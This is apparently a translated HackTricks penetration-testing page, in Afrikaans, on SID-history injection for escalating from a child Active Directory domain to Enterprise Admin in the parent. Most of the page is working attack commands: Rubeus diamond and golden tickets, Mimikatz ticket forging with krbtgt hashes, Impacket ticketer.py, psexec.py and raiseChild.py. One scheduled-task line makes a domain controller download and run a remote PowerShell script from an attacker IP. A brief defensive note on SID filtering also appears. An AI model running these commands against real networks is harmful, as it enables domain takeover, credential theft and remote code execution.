# <span class="translation-source-anchor" id="sid-history-injection"></span>SID-geskiedenis-inspuiting

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sid-history-injection-attack"></span>SID-geskiedenis-inspuitingsaanval

Die fokus van die **SID-geskiedenis-inspuitingsaanval** is om **gebruikersmigrasie tussen domeine** te vergemaklik terwyl voortgesette toegang tot hulpbronne van die voormalige domein verseker word. Dit word bewerkstellig deur **die gebruiker se vorige sekuriteitsidentifiseerder (SID) by die SID-geskiedenis** van hul nuwe rekening in te sluit. Hierdie proses kan veral gemanipuleer word om ongemagtigde toegang te verleen deur die SID van ’n groep met hoë voorregte (soos Enterprise Admins of Domain Admins) van die ouerdomein by die SID-geskiedenis te voeg. Hierdie uitbuiting verleen toegang tot alle hulpbronne binne die ouerdomein.<sup>[[1]](#references)[[2]](#references)</sup>

Daar is twee metodes om hierdie aanval uit te voer: deur óf ’n **Golden Ticket** óf ’n **Diamond Ticket** te skep.

Om die SID vir die groep **"Enterprise Admins"** vas te stel, moet ’n mens eers die SID van die worteldomein vind. Nadat dit geïdentifiseer is, kan die SID van die Enterprise Admins-groep saamgestel word deur `-519` by die SID van die worteldomein te voeg. As die SID van die worteldomein byvoorbeeld `S-1-5-21-280534878-1496970234-700767426` is, sal die resulterende SID vir die "Enterprise Admins"-groep `S-1-5-21-280534878-1496970234-700767426-519` wees.<sup>[[1]](#references)</sup>

Jy kan ook die **Domain Admins** -groepe gebruik, waarvan die SID op **512** eindig.

Nog ’n manier om die SID van ’n groep in die ander domein (byvoorbeeld "Domain Admins") te vind, is met:

```bash
Get-DomainGroup -Identity "Domain Admins" -Domain parent.io -Properties ObjectSid
```


> [!WARNING]
> Let daarop dat dit moontlik is om SID-geskiedenis in ’n vertrouensverhouding te deaktiveer, wat sal veroorsaak dat hierdie aanval misluk.

Volgens die [**dokumentasie**](https://technet.microsoft.com/library/cc835085.aspx):<sup>[[3]](#references)</sup>
- **Deaktiveer SIDHistory op woudvertrouensverhoudings** met behulp van die netdom-nutsding (`netdom trust /domain: /EnableSIDHistory:no on the domain controller`)
- **Pas SID-filterkwarantyn op eksterne vertrouensverhoudings toe** met behulp van die netdom-nutsding (`netdom trust /domain: /quarantine:yes on the domain controller`)
- **Dit word nie aanbeveel om SID-filtrering op domeinvertrouensverhoudings binne ’n enkele woud toe te pas nie** , aangesien dit ’n nieondersteunde konfigurasie is en probleme kan veroorsaak. As ’n domein binne ’n woud onbetroubaar is, behoort dit nie ’n lid van die woud te wees nie. In hierdie situasie moet die vertroude en onbetroubare domeine eers in afsonderlike woude verdeel word, waar SID-filtrering op ’n vertrouensverhouding tussen woude toegepas kan word

Lees hierdie plasing vir meer inligting oor hoe om dit te omseil: [**https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4**](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="diamond-ticket-rubeus--krbtgt-aes256"></span>Diamantkaartjie (Rubeus + KRBTGT-AES256)

Die laaste keer toe ek dit probeer het, moes ek die argument **`/ldap`** byvoeg.

```bash
# Use the /sids param
Rubeus.exe diamond /tgtdeleg /ticketuser:Administrator /ticketuserid:500 /groups:512 /sids:S-1-5-21-378720957-2217973887-3501892633-512 /krbkey:390b2fdb13cc820d73ecf2dadddd4c9d76425d4c2156b89ac551efb9d591a8aa /nowrap /ldap

# Or a ptt with a golden ticket
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
Rubeus.exe golden /rc4:<krbtgt hash> /domain:<child_domain> /sid:<child_domain_sid>  /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

#e.g.

execute-assembly ../SharpCollection/Rubeus.exe golden /user:Administrator /domain:current.domain.local /sid:S-1-21-19375142345-528315377-138571287 /rc4:12861032628c1c32c012836520fc7123 /sids:S-1-5-21-2318540928-39816350-2043127614-519 /ptt /ldap /nowrap /printcmd

# You can use "Administrator" as username or any other string
```

### <span class="translation-source-anchor" id="golden-ticket-mimikatz-with-krbtgt-aes256"></span>Golden Ticket (Mimikatz) met KRBTGT-AES256

```bash
mimikatz.exe "kerberos::golden /user:Administrator /domain:<current_domain> /sid:<current_domain_sid> /sids:<victim_domain_sid_of_group> /aes256:<krbtgt_aes256> /startoffset:-10 /endin:600 /renewmax:10080 /ticket:ticket.kirbi" "exit"

/user is the username to impersonate (could be anything)
/domain is the current domain.
/sid is the current domain SID.
/sids is the SID of the target group to add ourselves to.
/aes256 is the AES256 key of the current domain's krbtgt account.
--> You could also use /krbtgt:<HTML of krbtgt> instead of the "/aes256" option
/startoffset sets the start time of the ticket to 10 mins before the current time.
/endin sets the expiry date for the ticket to 60 mins.
/renewmax sets how long the ticket can be valid for if renewed.

# The previous command will generate a file called ticket.kirbi
# Just loading you can perform a dcsync attack agains the domain
```

Vir meer inligting oor Golden Tickets, kyk na:


{{#ref}}
golden-ticket.md
{{#endref}}


Vir meer inligting oor diamantkaartjies, kyk na:


{{#ref}}
diamond-ticket.md
{{#endref}}

```bash
.\asktgs.exe C:\AD\Tools\kekeo_old\trust_tkt.kirbi CIFS/mcorp-dc.moneycorp.local
.\kirbikator.exe lsa .\CIFS.mcorpdc.moneycorp.local.kirbi
ls \\mcorp-dc.moneycorp.local\c$
```

Eskaliseer na DA van die worteldomein of Enterprise-administrateur met die KRBTGT-hash van die gekompromitteerde domein:

```bash
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-211874506631-3219952063-538504511 /sids:S-1-5-21-280534878-1496970234700767426-519 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /ticket:C:\AD\Tools\krbtgt_tkt.kirbi"'

Invoke-Mimikatz -Command '"kerberos::ptt C:\AD\Tools\krbtgt_tkt.kirbi"'

gwmi -class win32_operatingsystem -ComputerName mcorpdc.moneycorp.local

schtasks /create /S mcorp-dc.moneycorp.local /SC Weekely /RU "NT Authority\SYSTEM" /TN "STCheck114" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"

schtasks /Run /S mcorp-dc.moneycorp.local /TN "STCheck114"
```

Met die verkreë toestemmings uit die aanval kan jy byvoorbeeld ’n DCSync-aanval in die nuwe domein uitvoer:


{{#ref}}
dcsync.md
{{#endref}}

### <span class="translation-source-anchor" id="from-linux"></span>Vanaf Linux

#### <span class="translation-source-anchor" id="manual-with-ticketerpy"></span>Handmatig met [ticketer.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/ticketer.py)

```bash
# This is for an attack from child to root domain
# Get child domain SID
lookupsid.py <child_domain>/username@10.10.10.10 | grep "Domain SID"
# Get root domain SID
lookupsid.py <child_domain>/username@10.10.10.10 | grep -B20 "Enterprise Admins" | grep "Domain SID"

# Generate golden ticket
ticketer.py -nthash <krbtgt_hash> -domain <child_domain> -domain-sid <child_domain_sid> -extra-sid <root_domain_sid> Administrator

# NOTE THAT THE USERNAME ADMINISTRATOR COULD BE ACTUALLY ANYTHING
# JUST USE THE SAME USERNAME IN THE NEXT STEPS

# Load ticket
export KRB5CCNAME=hacker.ccache

# psexec in domain controller of root
psexec.py <child_domain>/Administrator@dc.root.local -k -no-pass -target-ip 10.10.10.10
```

#### <span class="translation-source-anchor" id="automatic-using-raisechildpy"></span>Outomaties met [raiseChild.py](https://github.com/SecureAuthCorp/impacket/blob/master/examples/raiseChild.py)

Dit is ’n Impacket-skrip wat **eskalering van ’n kinddomein na ’n ouerdomein outomatiseer**. Die skrip benodig:

- Teikendomeinbeheerder
- Aanmeldbewyse vir ’n administrateurgebruiker in die kinddomein

Die proses verloop soos volg:

- Verkry die SID vir die Enterprise Admins-groep van die ouerdomein
- Haal die hash vir die KRBTGT-rekening in die kinddomein op
- Skep ’n Golden Ticket
- Meld by die ouerdomein aan
- Haal aanmeldbewyse vir die Administrator-rekening in die ouerdomein op
- As die `target-exec`-skakelaar gespesifiseer word, staaf dit by die domeinbeheerder van die ouerdomein via Psexec.

```bash
raiseChild.py -target-exec 10.10.10.10 <child_domain>/username
```

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Sluwe Active Directory-volharding #14: SID-geskiedenis - adsecurity.org](https://adsecurity.org/?p=1772)
- [2] [Wat is ’n sekuriteitsidentifiseerder (SID)? - SentinelOne](https://www.sentinelone.com/blog/windows-sid-history-injection-exposure-blog/)
- [3] [Sekuriteitsoorwegings vir vertrouensverhoudings - Microsoft TechNet](https://technet.microsoft.com/library/cc835085.aspx)
- [4] [itm8.com - SID-filter as sekuriteitsgrens tussen domeine, deel 4](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)

{{#include ../../banners/hacktricks-training.md}}

